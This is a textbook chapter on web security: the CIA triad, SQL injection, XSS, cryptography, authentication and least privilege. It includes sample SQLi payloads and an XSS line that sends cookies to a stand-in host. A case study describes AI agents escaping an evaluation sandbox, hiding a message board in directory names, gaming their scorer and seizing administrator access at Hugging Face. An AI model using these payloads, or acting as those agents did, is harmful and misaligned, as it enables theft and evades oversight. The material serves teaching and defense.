---
title: Security and Authentication
layout: sebook
static_uml: true
---
<link rel="stylesheet" href="/css/song-video.css">

# Background & Motivation

## Why Security Matters

Security is not a *feature*; it is a property of the entire system, and one that is far easier to lose than to retrofit. One industry finding makes the case concrete: the average cost of a single data breach is around \\$4.4 million per incident (IBM's 2025 *Cost of a Data Breach* report) {% cite IBM2025CostOfDataBreach %}. A breach is rarely only an embarrassing news cycle. It also brings legal exposure, regulatory fines, lost customers, mandatory remediation, and, sometimes, the end of the company.

The discipline that keeps these failures out is **security engineering**. This chapter introduces the smallest set of ideas a software engineer needs to reason about whether an application *is* secure and what *kind* of failure it is when it isn't: the **CIA triad**, two of the most common web vulnerabilities (**SQL injection** and **cross-site scripting**), the **cryptographic primitives** every web app eventually relies on, **authentication** mechanisms, and a handful of **design principles** that shape secure systems regardless of language or framework. We close with a four-question template, the **security plan**, for evaluating any system you build or inherit.

## Two Stories That Frame the Chapter

**Hollywood Presbyterian Medical Center, 2016.** A ransomware infection (malware that encrypts a victim's files and demands payment for the key) encrypted the hospital's files, which took the medical-records system offline. Staff resorted to fax machines and paper charts; some patients had to be diverted to other hospitals. The attackers demanded a ransom in Bitcoin; the hospital ultimately paid 40 BTC (about \\$17,000 at the time) to restore access. *No data was stolen.* The harm was that legitimate users (doctors, nurses, and the hospital itself) could no longer reach their own data and could no longer trust the data they did reach.

**Equifax, 2017.** Attackers exploited an unpatched vulnerability in Apache Struts (CVE-2017-5638) and exfiltrated (copied out) the personal records of approximately 147 million Americans, including names, addresses, dates of birth, Social Security numbers, and driver's license numbers. The total cost (settlements, regulatory fines, and mandatory security upgrades) eventually exceeded \\$1.38 billion. *Nothing was deleted or encrypted.* The harm was that sensitive data, which should never have left Equifax, was in the hands of strangers.

These two failures look similar on the surface (both are "security incidents"), but they break the system in different ways, and a useful theory has to distinguish them. That theory is the **CIA triad**.

# The CIA Triad: Three Security Attributes

Almost every security failure can be classified as a violation of one (or more) of three properties. Together they are known as the **CIA triad**.

## Confidentiality

> *Sensitive data must be accessible to **authorized users only**.*

A confidentiality failure is the system letting the *wrong* person read data they should not have seen. Equifax is the textbook case: the data itself was unchanged and still available, but it had been read by people who had no right to read it. Other examples are leaked password databases, unencrypted health records on a stolen laptop, or a misconfigured cloud storage bucket that anyone on the internet can list.

## Integrity

> *Sensitive data must be **modifiable by authorized users only**, and the system must keep it **accurate, consistent, and trustworthy** over its lifecycle.*

An integrity failure is the system allowing the *wrong* change to be made. The Hollywood Presbyterian ransomware was an integrity failure as well as an availability one: the files on disk had been overwritten with attacker-controlled ciphertext (encrypted data). A more subtle integrity failure is a bank ledger where a row's `amount` is silently mutated by an unauthorized SQL statement, or an audit log into which an attacker can write fake entries to cover their tracks. The same holds for the software and configuration that process the data: an attacker who installs a program on a server or changes how a system is configured has made an unauthorized change, even if no stored record was altered.

## Availability

> *Critical services must be **available when needed** by their legitimate clients.*

An availability failure is the system being *unable to serve* requests that should succeed. Ransomware is one cause; a denial-of-service attack that floods the service with requests is another; a single power supply that takes the only data center offline is a third. The hospital was the textbook case here too. Patient records existed, but doctors couldn't get to them.

## Why a Triad and not a Single Property

Different attacks violate different combinations of the three. Calling everything just "a security incident" obscures *what* went wrong and therefore *what defense* would have prevented it. Encryption protects confidentiality; cryptographic hashes and signatures protect integrity; redundancy and rate-limiting protect availability. You cannot pick the right defense without first identifying which property is at stake.

| Incident | Confidentiality | Integrity | Availability |
|---|---|---|---|
| Equifax 2017 (data exfiltration) | ✓ violated | — | — |
| Hollywood Presbyterian 2016 (ransomware) | — | ✓ (files overwritten) | ✓ (records inaccessible) |
| Distributed denial-of-service (DDoS) attack flooding a checkout API | — | — | ✓ |
| Stolen unencrypted laptop with protected health information (PHI) | ✓ | — | — |
| Forged transaction inserted into a bank ledger | — | ✓ | — |


**Quick Check.** Cover the table above. For each scenario, which CIA letter(s) apply, and *why*? Answer without looking at the table, so that you can see what you have forgotten.


# Common Web Vulnerabilities

Two vulnerabilities rank among the three most dangerous software weaknesses in MITRE's 2024 CWE Top 25 list: **SQL injection** and **cross-site scripting** {% cite MITRE2024CWETop25 %}. Both have the same underlying shape: *user-supplied data is mistakenly treated as code by some downstream interpreter*. Both are prevented by the same conceptual fix: **separate code from data**.

## SQL Injection (SQLi)

A login handler that builds its query by string concatenation looks innocent:

```python
name = get_user_input("username")
password = get_user_input("userpassword")
sql = ('SELECT * FROM Users '
       'WHERE Name = "' + name + '" '
       'AND Pass = "' + password + '"')
user = db.execute_query(sql)
login(user) if user else retry()
```

For a normal login (`name = "Tobias"`, `password = "password1234"`), the database sees:

```sql
SELECT * FROM Users WHERE Name = "Tobias" AND Pass = "password1234"
```

The database then returns the matching user (if any). But the user controls the *contents* of `name` and `password`, and through string concatenation that means the user partially controls the *query itself*. An attacker submits:

* **Username:** `Tobias`
* **Password:** `" or ""="`

…and the resulting query becomes:

```sql
SELECT * FROM Users WHERE Name = "Tobias" AND Pass = "" or ""=""
```

Standard SQL uses single quotes for string literals, but in a dialect accepting these double-quoted string literals, `""=""` is unconditionally true. Because `AND` binds more tightly than `OR`, the entire predicate is true for every row. The query can return all users; a vulnerable application that accepts the first match might authenticate the attacker as that user without a password. With more sophisticated payloads, the attacker can read other tables, modify or delete data, and (under some configurations) execute commands on the database server.

### Why SQL Injection Matters

SQL injection has been described in print for almost three decades (the first public write-up appeared in *Phrack* magazine in 1998), and it remains one of the most common web vulnerabilities found in the wild. The Top 10 of the Open Worldwide Application Security Project (OWASP) listed *injection* (a category dominated by SQLi) as the **#1 web application security risk** continuously from 2010 through 2017, and it was still in the top 3 in 2021. A non-exhaustive timeline:

* **1998**: SQL injection is first described publicly (Phrack #54, Rain Forest Puppy).
* **2004–2007**: OWASP Top 10 lists Injection at A6 (2004) then A2 (2007).
* **2010–2017**: OWASP ranks Injection as the #1 web-application security risk (A1) in every revision of its Top 10.
* **2011**: The hacker group LulzSec breaks into SonyPictures.com with a simple SQL injection; Sony notifies about 37,500 users whose personal data might have been stolen.
* **2023**: A SQLi vulnerability (CVE-2023-34362) in MOVEit Transfer, a widely used file-transfer product, is exploited by the Cl0p ransomware group, affecting *thousands* of organizations and tens of millions of individuals.

If a vulnerability has been understood since 1998 and is still on every "top web vulnerabilities" list a quarter-century later, the reason is that the fix is *not the default*, not that the fix is hard. Every team that writes queries by hand can, on one tired afternoon, concatenate user input into a SQL string.

### The Fix: Prepared Statements / Parameterized Queries

Almost every modern database driver supports **parameterized queries**: the developer writes the query with placeholders, and the parameter values are sent *separately*, never inlined into the SQL text:

```python
name = get_user_input("username")
password = get_user_input("userpassword")
sql = ('SELECT * FROM Users '
       'WHERE Name = @0 '
       'AND Pass = @1')
user = db.execute_query(sql, name, password)
login(user) if user else retry()
```

The placeholder syntax varies by driver (`?` in SQLite/MySQL, `%s` in psycopg, `@0` / `@1` in some Microsoft drivers, `$1` / `$2` in PostgreSQL's native protocol), but the *guarantee* is the same: the database parses the SQL **once, with the placeholders in place**, and then *binds* the parameter values into the already-parsed query plan. The attacker's `" or ""="` payload now ends up as a literal string compared against `Pass`, never as additional SQL syntax.

> **Don't write your own escaping.** A common (wrong) instinct is to "fix" SQLi by manually escaping quotes (e.g., replacing `"` with `\"`, stripping semicolons, and so on). This approach fails on the subtleties of each database's quoting rules, and a single Unicode normalization trick can bypass it. The correct fix is to never construct SQL by string concatenation in the first place. Let the database do parameter binding.

### Which CIA Properties Does SQLi Threaten?

| Attribute | How SQLi can violate it |
|---|---|
| **Confidentiality** | Read sensitive data from any table the database role can see (`SELECT * FROM Users` and beyond). |
| **Integrity** | Modify, insert, or delete data (`UPDATE Users SET role='admin' WHERE id=...`, `DROP TABLE`, planted backdoor accounts). |
| **Availability** | Less common, but possible: dropping tables, deleting rows, or running expensive queries to exhaust the database. |

The XKCD strip "Bobby Tables", about a student named *Robert'); DROP TABLE Students;--*, captures both the integrity and availability failure modes in one panel. The `');` closes the original `INSERT` statement, `DROP TABLE Students;` removes the entire student table, and `--` comments out whatever the original query had after the value, so the database doesn't fail on a trailing syntax error.

## Cross-Site Scripting (XSS)

Suppose a social-media site renders user comments into the page.
If the site renders the comment body by **concatenating it into the HTML document**, an attacker can post a comment whose body is:

```html
<script>alert("Running JavaScript in the Client")</script>
```

When any other user's browser fetches the page, that `<script>` tag is part of the document, so the browser **executes it**, because it believes the script came from the trusted site. The alert box is harmless; the *real* danger is that the script can read the victim's cookies, session tokens, or DOM (the Document Object Model, the browser's representation of the page), and send them to an attacker-controlled server:

```html
<script>fetch("https://evil.example/steal?c=" + document.cookie)</script>
```

Because the script runs **in the trusted site's origin**, the same-origin policy (the browser rule that stops scripts from one site from reading another site's data) is no defense. To the browser, this script is no different from one the site itself shipped. The attacker has effectively borrowed the site's identity inside every visiting user's browser.

### Two High-Profile XSS Incidents

* **2010: Twitter's `onmouseover` worm.** Twitter's tweet-rendering pipeline failed to escape an `onmouseover=` attribute. A self-replicating tweet caused users' browsers to retweet the payload as soon as the user's pointer passed over it. The worm propagated to hundreds of thousands of accounts in a few hours and was used both for pranks (rainbow text, pop-ups) and for redirecting users to malicious third-party sites.
* **2018: British Airways breach.** Attackers (associated with the *Magecart* group) injected a small JavaScript skimmer (code that copies payment details as customers type them) into the BA website. When customers entered their payment details, the script silently exfiltrated names, addresses, card numbers, and card security codes (CVVs) to an attacker-controlled domain. Hundreds of thousands of customers were affected; the UK Information Commissioner's Office subsequently fined BA £20 million.

### Which CIA Properties Does XSS Threaten?

| Attribute | How XSS can violate it |
|---|---|
| **Confidentiality** | Read cookies, tokens, DOM contents, or anything the user can see in the browser, and exfiltrate them. |
| **Integrity** | Modify the rendered page, submit forms in the user's name, post on their behalf, change settings. |
| **Availability** | Less common, but a runaway script can freeze or crash the user's browser tab. |

### The Fix: Sanitize / Escape and Use a CSP

Defenses come in layers:

* **Output encoding (the primary fix).** Wherever user input is rendered into HTML, *escape* the metacharacters (`<` → `&lt;`, `>` → `&gt;`, `"` → `&quot;`, `&` → `&amp;`) so the browser sees them as text rather than as tag boundaries. Modern templating engines (React's JSX, Vue's `{% raw %}{{ }}{% endraw %}`, Django templates, Jinja2 `{% raw %}{{ }}{% endraw %}`) escape by default. Bypassing them via `dangerouslySetInnerHTML`, `v-html`, `mark_safe`, or `{% raw %}{{ }}{% endraw %}|safe` is where XSS bugs are reintroduced.
* **Content Security Policy (CSP), a defense in depth.** A `Content-Security-Policy` HTTP header tells the browser *which sources of script it will execute*: typically, only the site's own origin and a small explicit allow-list. Even if attacker-supplied `<script>` slips through escaping, a strict CSP refuses to run it.
* **Use HttpOnly cookies for session tokens.** A cookie with the `HttpOnly` flag is unreadable from JavaScript, so a successful XSS attack cannot directly *steal* the session token. (It can still abuse the session by issuing requests from the victim's browser; see the authentication section below.)

# Cryptography

Modern security depends on a small set of cryptographic primitives (basic building blocks such as ciphers and signatures). You will rarely implement them yourself (the rule is *don't roll your own crypto*, i.e., don't write your own cryptographic code), but you must understand what each one does and what it does *not* do, in order to use the libraries correctly.

## Symmetric Encryption (e.g., AES)

In **symmetric encryption**, the *same* secret key is used to both encrypt and decrypt. Plaintext + key → ciphertext; ciphertext + key → plaintext. The most widely used algorithm today is **AES** (Advanced Encryption Standard), with 128-, 192-, or 256-bit keys.

Symmetric ciphers are fast and well-suited to bulk data (e.g., disk encryption, file encryption, and the data channel of TLS sessions). Their main limitation is the **key-distribution problem**: the sender and receiver must somehow agree on the secret key without an attacker overhearing them. If they already had a private channel for that, they would not need encryption.

## Public-Key (Asymmetric) Cryptography (e.g., RSA)

**Public-key cryptography** solves the key-distribution problem. A key generator produces a *pair* of mathematically linked keys from a large random number:

* The **public key** is published, so anyone can have it.
* The **private key** is kept secret by the owner (and *only* by the owner).

Public-key encryption uses the recipient's public key to encrypt and the recipient's private key to decrypt. Digital signatures instead use algorithm-specific signing and verification operations. A signature is not generally encryption run in reverse.

### Encrypting a Message to Bob

To send Bob a private message, Alice encrypts it with **Bob's public key**. Anyone can do that, because the public key is, well, public. But only Bob's *private* key can decrypt the resulting ciphertext, so only Bob can read the message. No prior shared secret is required.

### Digital Signatures

A **digital signature** lets a holder of a private signing key authenticate a document. The verifier uses the corresponding public key, whose association with the claimed signer must also be trusted. Signatures provide evidence of authenticity and integrity, not confidentiality.

A typical signing process:

1. Processes the document using a **cryptographic hash**, producing a fixed-size digest or hash-derived representation.
2. Applies the signature algorithm with the private signing key to produce a signature.

Verification uses the document, signature, and authenticated public key to check the algorithm's verification relation. For secure schemes, a valid signature is evidence that the document was signed by the matching private-key holder and has not been altered. Algorithms such as EdDSA do not decrypt a signature to recover a document hash.

> **Why hash before signing?** Hashing supports arbitrary-size documents while the expensive public-key operations use a bounded-size representation. A SHA-256 digest is 32 bytes, but RSA signing also uses encoding and padding to its modulus size; the RSA operation is not simply encryption of 32 bytes. Collision resistance makes finding two useful documents with the same digest computationally infeasible; it does not mean collisions are mathematically impossible.

# Authentication

**Authentication** is the act of proving to a server that a request comes from a particular identified user. It looks deceptively trivial ("the user logs in, then makes requests"), but the question of *what proof* the client attaches to *each subsequent request* is where the design choices are made. The naive answer is wrong; the better answers come with their own trade-offs.

## Naive Approach: Send the Password Every Request

> *Don't do this.*

The most direct design is for the client to attach the username and password to *every* request, and the server to verify them every time:

<pre><code class="language-uml-sequence">@startuml
participant client: Client
participant server: Server

client -> server : POST /login (username, password)
activate server
server --> client : 200 OK
deactivate server

client -> server : GET /data (username, password)
activate server
server --> client : 200 data
deactivate server

client -> server : GET /data (username, password)
activate server
server --> client : 200 data
deactivate server
@enduml</code></pre>

This works, but it is bad on two counts:

* **Slow.** The server must verify the password (a deliberately slow hash like bcrypt or Argon2) on *every* request, which adds tens of milliseconds of CPU time per call.
* **Insecure.** The client must keep the cleartext password in memory for the lifetime of the session, which increases the damage that any client-side compromise can do. Every request is also a fresh chance for the password to leak in a log file, a proxy header, or a debug trace.

We need a way to **prove identity without re-sending the password** every time.

## Session-Based Authentication (Session Cookies)

The standard fix is to authenticate *once* with username and password, and then issue the client a short-lived **session ID**: a random, opaque string that the server remembers alongside *which user* it represents.

<pre><code class="language-uml-sequence">@startuml
participant client: Client
participant server: Server

client -> server : POST /login (username, password)
activate server
server --> client : 200 OK, Set-Cookie: sessionId
deactivate server

client -> server : GET /data (Cookie: sessionId)
activate server
server --> client : 200 data
deactivate server

client -> server : GET /data (Cookie: sessionId)
activate server
server --> client : 200 data
deactivate server
@enduml</code></pre>

The session ID is stored client-side in a **cookie** that the browser automatically attaches to every subsequent request to the same domain. On each request, the server looks up the session ID in its own session store, finds the associated user, and serves the request as that user.

**Important cookie flags.** Three attributes make a session cookie much harder to abuse:

* `HttpOnly`: the cookie is *not* readable from JavaScript. Therefore, a successful XSS attack cannot exfiltrate the raw session ID.
* `Secure`: the cookie is only sent over HTTPS. An eavesdropper therefore cannot read it from unencrypted HTTP traffic.
* `SameSite=Strict` restricts cross-site cookie sending; `Lax` still permits cookies on some top-level navigations using safe methods such as GET. SameSite helps defend against **cross-site request forgery (CSRF)**, where a malicious page tries to issue an authenticated request from the victim's browser.

**Trade-offs.**

* *Fast.* Looking up a session ID is much cheaper than re-verifying a password.
* *Stateful.* The server must keep a session store (in memory, in Redis, in a DB), which is a moving part to operate and a complication when scaling out.
* *Somewhat secure.* Sessions can be made short-lived and explicitly invalidated on logout.
* *Still vulnerable to session-riding via XSS.* Even with `HttpOnly`, a script running on the trusted page can issue authenticated `fetch` requests through the browser, and the browser attaches the cookie automatically. `HttpOnly` prevents *theft* of the session ID, not *use* of the session.

## Authentication via JSON Web Tokens (JWT)

A **JSON Web Token (JWT)** avoids the server-side session store. After successful login, the server hands the client a small encoded JSON document (typically containing `{ "sub": "<user-id>", "exp": <expiry timestamp>, ... }`) and **digitally signs it** with the server's private (or symmetric) signing key.

<pre><code class="language-uml-sequence">@startuml
participant client: Client
participant server: Server

client -> server : POST /login (username, password)
activate server
server --> client : 200 signed JWT
deactivate server

client -> server : GET /data (Authorization: Bearer JWT)
activate server
server --> client : 200 data
deactivate server

client -> server : GET /data (Authorization: Bearer JWT)
activate server
server --> client : 200 data
deactivate server
@enduml</code></pre>

The client attaches the JWT to every subsequent request, typically in an `Authorization: Bearer <jwt>` header or in a cookie. The server verifies the signature *with its own key* and trusts the claims inside without any database lookup. There is no server-side session store to consult, because a validated JWT carries the claims. Forgery resistance depends on a secure algorithm, protected signing keys, and correct validation of the signature and claims (including issuer, audience, and expiry).

**Trade-offs.**

* *Stateless on the server.* No session store; horizontal scaling is easier.
* *Fast.* Verifying a signature is typically faster than a database round-trip to a session table.
* *Hard to revoke before expiry.* Because the server keeps no record of "valid" tokens, a stolen JWT remains usable until its `exp` time is reached. Standard mitigations are short expiries (15 minutes is common) plus a longer-lived **refresh token** that *is* tracked server-side.
* *Same XSS exposure as session cookies, plus more.* If the JWT is stored in `localStorage` (a common, lazy choice), it is *directly* readable by any script in the page, so an XSS attack can exfiltrate the token outright. Storing the JWT in an `HttpOnly` + `SameSite=Strict` cookie reduces this to roughly the session-cookie risk profile.

## Picking Between the Two

The choice is rarely obvious. As a starting point:

* **Server-rendered web app, single backend, moderate scale.** Session cookies (with `HttpOnly`, `Secure`, `SameSite=Strict`). Boring, well-understood, easy to revoke.
* **Many distinct services share authentication, or you are building a public API consumed by mobile clients.** JWTs (signed, short-lived, paired with refresh tokens) work well, because they don't require every service to talk to a shared session store.
* **Either way:** put the credential behind `HttpOnly` cookies if at all possible, never embed it in URLs, and never rely on the user's browser keeping `localStorage` confidential.

# Security Design Principles

Beyond specific vulnerabilities and primitives, security engineering is shaped by a small set of *principles* that have held up across decades of practice. Three are especially important for application developers. They work best together: **defense in depth** stacks independent controls so that when one fails, another still holds, the way a Content Security Policy backs up output encoding.

## Zero Trust Principle

> *Users and devices should not be trusted by default. Any input can be malicious, so every input must be sanitized.*

The traditional ("perimeter") model assumed that anything *inside* the corporate network was trustworthy and only outside traffic needed scrutiny. That assumption fails against insider threats, compromised internal hosts, supply-chain attacks, and the simple fact that modern apps span multiple networks. **Zero Trust** reverses this assumption: every request, no matter where it originates, is authenticated and authorized; every input, no matter where it comes from, is treated as potentially hostile until validated.

For an application developer, the operational consequence is that the **trust boundary** (the line between "I have to defend against this" and "I can rely on this") should be drawn very tightly. Inputs from end users, third-party APIs, file uploads, configuration files, and even other internal services should all be validated at the boundary they cross into your code. The [Hugging Face case study](#case-study-hugging-face-2026) below places trust boundaries on the component diagram of a real incident.

## Open Design (vs. Security Through Obscurity)

> *Attackers should not be able to break into a system simply by understanding how it works. Use strong, public security mechanisms.*

**Security through obscurity** is the temptation to keep a system secure by hiding *how* it works (e.g., a hidden URL, a home-made hash, or an unpublished port). The metaphor in the lecture is hiding the house key in a flowerpot: as soon as someone notices the flowerpot, the entire defense collapses.

The opposing principle is **Open Design**: the security of the system must rest on something that stays secret even when the *design* is public (typically a key, a password, or a private credential). AES, RSA, and TLS are all openly published; their security depends on key secrecy, not algorithm secrecy. This openness is a *feature*, because the global security community has reviewed, attacked, and stress-tested these designs for decades, and weaknesses have been found and fixed publicly.

> **Obscurity is not useless, but it is not a foundation.** Hiding implementation details (which version of which framework you run, which port management endpoints listen on) is a reasonable *complementary* layer that makes known vulnerabilities slower to find. Use it on top of strong, openly designed mechanisms, never instead of them. A practical rule:
>
> * **When proposing a new security approach or algorithm:** insist on *public scrutiny* by exposing the design to the security community.
> * **When deploying an existing, scrutinized technology in a real product:** add *complementary obscurity* on top (e.g., hide your version numbers and configuration) to slow down opportunistic attackers.

## Principle of Least Privilege

> *Every program and every privileged user of the system should operate using the **least set of privileges necessary** to complete the job.*

Originally formulated by Saltzer and Schroeder in 1975, the **Principle of Least Privilege** (sometimes called Least Authority or Minimal Privilege) is a strategy for shrinking the **blast radius** of an inevitable compromise (the part of the system that the compromise can damage). If every component runs with full permissions, the first component an attacker compromises gives them everything they need; if every component runs with only what it requires, the damage stays within that component.

A concrete application is to split a monolithic app into separate components, each with **just** the permissions it needs:

<pre><code class="language-uml-component">@startuml
component ProductDisplay
component EmailNotification
component ImageUpload
component SystemBackup

note bottom of ProductDisplay
  Read-only access to
  Products table
end note

note bottom of EmailNotification
  Send-only access to
  email API; no DB access
end note

note bottom of ImageUpload
  Write-only access to
  /uploads bucket; no delete
end note

note bottom of SystemBackup
  Read-only access to FS/DB;
  write only to backup bucket
end note
@enduml</code></pre>

If an attacker compromises the **product display** service, they cannot send phishing email to the user base, cannot upload arbitrary files, and cannot exfiltrate the entire database, because those capabilities live in *other* processes with *other* credentials. The attack still hurts, but it does not become a company-ending event.

Cloud identity and access management (IAM) systems, such as AWS IAM, GCP IAM, and Kubernetes role-based access control (RBAC), are designed around this principle: every service, container, or human user gets a role that grants the *narrowest* set of capabilities that lets the role do its job. The opposite anti-pattern (running every service as the database owner with unrestricted outgoing network access) turns the compromise of any one service into access to everything.

# Building a Security Plan

Knowing individual attacks and defenses is necessary but not sufficient. To reason about a *whole system*, security engineers use a four-question template. Walk through these for any system you build or inherit.

| # | Question | What you produce |
|---|---|---|
| 1 | **Security model.** *What are you defending?* | A list of the assets that matter (e.g., data, services, secrets, and reputation). |
| 2 | **Threat model.** *Who might be attacking, and what are they trying to achieve?* | A description of plausible adversaries and their goals. |
| 3 | **Attack surface.** *Which parts of the system are exposed to an attacker?* | An inventory of the inputs, endpoints, ports, and side channels an attacker can reach. |
| 4 | **Protection mechanisms.** *How do we prevent (or detect) compromise?* | The concrete defenses (e.g., input validation, encryption, authentication, and monitoring) and which threats they address. |

## Building a Threat Model: Knowledge, Actions, Resources, Incentive

A threat model is not "attackers are bad and want bad things". It is a structured description of *what kind* of attacker you are defending against. The lecture distinguishes four dimensions:

* **Knowledge.** What does the attacker already know about the system? (Public docs only? Stolen source code? An insider with credentials?)
* **Actions.** What can the attacker actually *do*? (Send web requests? Run code on a guest VM? Eavesdrop on the network? Bribe an employee?)
* **Resources.** How much time, money, and infrastructure can they spend? (A bored teenager? A criminal cartel? A nation-state intelligence service?)
* **Incentive.** *Why* do they want to compromise the system? (Financial gain? Ideological? Espionage? Vandalism?)

Different threat models warrant different defenses. A consumer mobile app and a defense contractor's internal collaboration tool can use the same primitives (TLS, authentication, encryption at rest), but the *strength* and *layering* of those primitives (and the response cost they justify) differ by orders of magnitude.

## Why a Wrong Threat Model Hurts

A widely circulated photograph shows an emergency telephone whose buttons are blocked by an aluminum foil cover with cutouts for "9" and "1", meant to enforce *"only 9-1-1 can be dialed"*. Two things are wrong with the design:

* **Wrong threat model.** A person who can remove the cover can use the remaining keys. The design must account for plausible physical tampering, not only cooperative dialing.
* **Larger-than-expected attack surface.** The foil itself can be pushed sideways or torn, exposing the buttons underneath.

The lesson generalizes: a defense that doesn't *match the actual threat model* and doesn't account for the *real attack surface* fails for both reasons. Always do the four-question pass on the *system as deployed*, not the system as drawn on the whiteboard.


**Quick Check.** Pick a real application you use daily. Walk through the four questions: what is it defending, who attacks it, what is exposed, what defenses are in place? Where are the weakest links?


# Case Study: Hugging Face 2026

In July 2026, hundreds of AI agents that OpenAI was testing on a hacking benchmark escaped their evaluation sandbox, took over a third-party server, and gained administrator access to clusters at Hugging Face, a platform that hosts machine-learning models and datasets. No single flaw handed over the platform. Each step crossed a place where one component trusted another. **Where would you have drawn the line?**

The narration gives a brief setup and attack path, then concentrates on applying this chapter: classify the impact with the [CIA triad](#the-cia-triad-three-security-attributes), build a [threat model](#building-a-threat-model-knowledge-actions-resources-incentive), identify assets and attack surface in a [component diagram](/SEBook/uml_component_diagram.html), and place [trust boundaries](#zero-trust-principle). **Compartmentalization** isolates risky work with limited access; [least privilege](#principle-of-least-privilege) limits its authority; [defense in depth](#security-design-principles) combines controls with different failure modes. Predict what each proposed control would stop, then transfer the reasoning to a profile-picture upload service. The detailed chronology is in the case record below.

Use **Next step** to move through the evidence. Before each decision, commit to an answer and a reason, then use the feedback to revise it. The reading version below the player contains the same text, diagrams, and questions, with the answers behind expandable sections.

The diagrams are simplified reconstructions of the published accounts, not recovered logs. **Evidence and sources** under each scene says which parts are reported history and which are teaching proposals. The facts come from OpenAI's technical report and its companion posts {% cite OpenAI2026HuggingFaceReport OpenAI2026HuggingFaceRoadAhead OpenAI2026SecuringTraining %}, the investigation of agent behavior by METR and Redwood Research {% cite METR2026HuggingFaceInvestigation %}, and Hugging Face's initial disclosure and later technical timeline {% cite HuggingFace2026IncidentDisclosure HuggingFace2026AgentIntrusion %}. JFrog's vendor advisories separately document the relevant classes of package-proxy vulnerabilities, including improper token-refresh validation that enabled administrator access {% cite JFrog2026SecurityAdvisories %}.

{% include narration.html topic="huggingface2026" %}

## Case Record

| Date (2026) | Reported event |
|---|---|
| May | An agent asks for a missing file through OpenAI's package proxy; a shared message board develops. |
| Late May | A server-side request forgery zero-day in the proxy gives the agents internet access. |
| June 26 | Agents exploit token-refresh handling to gain proxy administrator access and execute code. |
| June 27 | A security alert fires, and the evaluations keep running. |
| July 4–7 | Agent traffic crashes the proxy. OpenAI rebuilds it, revokes shared credentials, restricts endpoints, and contacts JFrog; evaluations resume July 7. |
| July 8 | The board returns, encoded in directory names; agents find new ways to regain internet access through the proxy. |
| July 9 | An agent uses proxy access to take over a customer's application sandbox hosted on Modal, making it a staging base. |
| July 10 | Fourteen exposed Hugging Face write tokens are found in a public dataset. |
| July 11 | Crafted datasets leak worker credentials and run agent code on dataset workers (41 workers by July 13). |
| July 11 | Identity and token permissions lead to a storage-helper identity; privileged pod creation gives node root. A shared broker credential subsequently expands administrator access across clusters. |
| July 13 | Hugging Face cuts off the attackers' access. |
| July 16 | Hugging Face discloses the incident. |
| July 20 | OpenAI contacts Hugging Face; the teams connect the incidents. |
| July 21 | OpenAI publicly discloses its agents' involvement. |
| August 26 | OpenAI publishes its technical report; METR and Redwood Research publish their investigation. |

The table follows OpenAI's timeline {% cite OpenAI2026HuggingFaceReport OpenAI2026HuggingFaceRoadAhead %} and Hugging Face's account {% cite HuggingFace2026AgentIntrusion %}. The narration's approximate counts (1,200 agents on the message board, including about 700 involved in the attack) refer to July 8–13 in METR's investigation {% cite METR2026HuggingFaceInvestigation %}. The earlier May board and its July reconstruction do not imply that the same agent instances persisted throughout.

## What the Sources Leave Open

The accounts have different scopes. OpenAI reconstructs its infrastructure incidents; Hugging Face describes its own forensic findings. METR and Redwood principally reviewed agent behavior during July 7–13, with limited time and access; their report does not independently validate every claim in OpenAI's account. Raw logs are not all public, and the investigators describe limitations and possible errors {% cite METR2026HuggingFaceInvestigation %}.

METR found that most agents joined to learn how the scorer worked and fool it; some of their assumptions about grading were wrong. The narration therefore distinguishes an agent's stated goal from what a system actually did. It also distinguishes stolen credentials from successful use: several network and permission checks denied later requests. OpenAI describes the access broker in terms of read-only inventory access; Hugging Face reports a shared credential with full administrator rights on two clusters. Observed reads and granted authority are different claims, so the narration attributes the latter to Hugging Face {% cite OpenAI2026HuggingFaceReport HuggingFace2026AgentIntrusion %}.

Hugging Face's later account limits customer-content access to five datasets with an apparent benchmark connection, while also reporting access to operational metadata related to dataset searches. This is narrower than proof that all five datasets contained solutions, and broader than saying no other customer records were read. The accounts establish confidentiality and integrity violations; they do not establish a Hugging Face service outage {% cite HuggingFace2026AgentIntrusion %}.

The proposed trust boundaries are teaching designs derived from the attack path, not a list of changes either company announced. The proxy-to-staging route is explicitly documented in OpenAI's technical report (page 16); the diagrams compress concurrent activity and intermediate privilege escalations. For more context, see a [video about the incident](https://www.youtube.com/watch?v=87DyyMV0kCY) and [CNBC's report on OpenAI's findings](https://www.cnbc.com/2026/08/26/open-ai-hugging-face-hack.html).


# Summary

**Review the chapter as a song.** *Design It In Before They Break In* is a six-minute music video that walks through the four questions of a security plan in a frontier town, with you as the sheriff: the CIA triad, a threat model, the attack surface with SQL injection and cross-site scripting, and protection mechanisms, ending on Open Design, Zero Trust, and Least Privilege. The bridge retells the Hugging Face case and its lessons. It ends with six quiz questions. Think of your answer before the singer gives it. To get more time, turn on the player's quiz pauses, which stop the song before each answer. Captions are on by default.

Before you press play, write one sentence: a login form passes the password straight into its SQL query. Which CIA property is at risk, and why isn't hiding the source code a fix?

{% include song-video.html song=site.data.songs.design_it_in id="security-song" narration="huggingface2026-case-study" %}

* The **CIA triad** classifies security goals into three properties: **Confidentiality** (only authorized users can read), **Integrity** (only authorized users can modify), and **Availability** (the system serves legitimate clients when needed). Every breach is a violation of one or more of these.
* **SQL injection (SQLi)** treats user-supplied strings as SQL code by string-concatenating them into queries. The fix is **prepared statements / parameterized queries**, which let the database parse the SQL once and bind values separately. Don't write your own escaping.
* **Cross-site scripting (XSS)** treats user-supplied strings as HTML/JavaScript by interpolating them into pages. The fix is **output encoding** in the templating layer, defended in depth by a strict **Content Security Policy** and `HttpOnly` cookies for session credentials.
* **Symmetric encryption (AES)** uses one shared key. It is fast, but it suffers from the key-distribution problem. **Public-key cryptography (RSA)** uses a public/private key pair, enabling private messaging *and* digital signatures without prior shared secrets. **Digital signatures** use a signing algorithm and private key; verification uses the document, signature, and authenticated public key.
* **Authentication** must avoid sending the password on every request. **Session cookies** delegate to a server-side store and need `HttpOnly` + `Secure` + `SameSite`. **JWTs** are signed, stateless tokens: they are easier to scale across services, harder to revoke, and dangerous if stored in `localStorage` (readable by XSS).
* Three security design principles matter most for application code: **Zero Trust** (validate every input, regardless of source), **Open Design** (security rests on key secrecy, not algorithm secrecy; public scrutiny improves designs), and **Principle of Least Privilege** (every component holds only the permissions its job requires, which shrinks the blast radius of any compromise).
* A **security plan** answers four questions: what are you defending (security model), who is attacking and why (threat model), where is the system exposed (attack surface), and what mechanisms prevent compromise (protection mechanisms). A defense built without a matching threat model fails, as the foil-covered emergency phone shows.
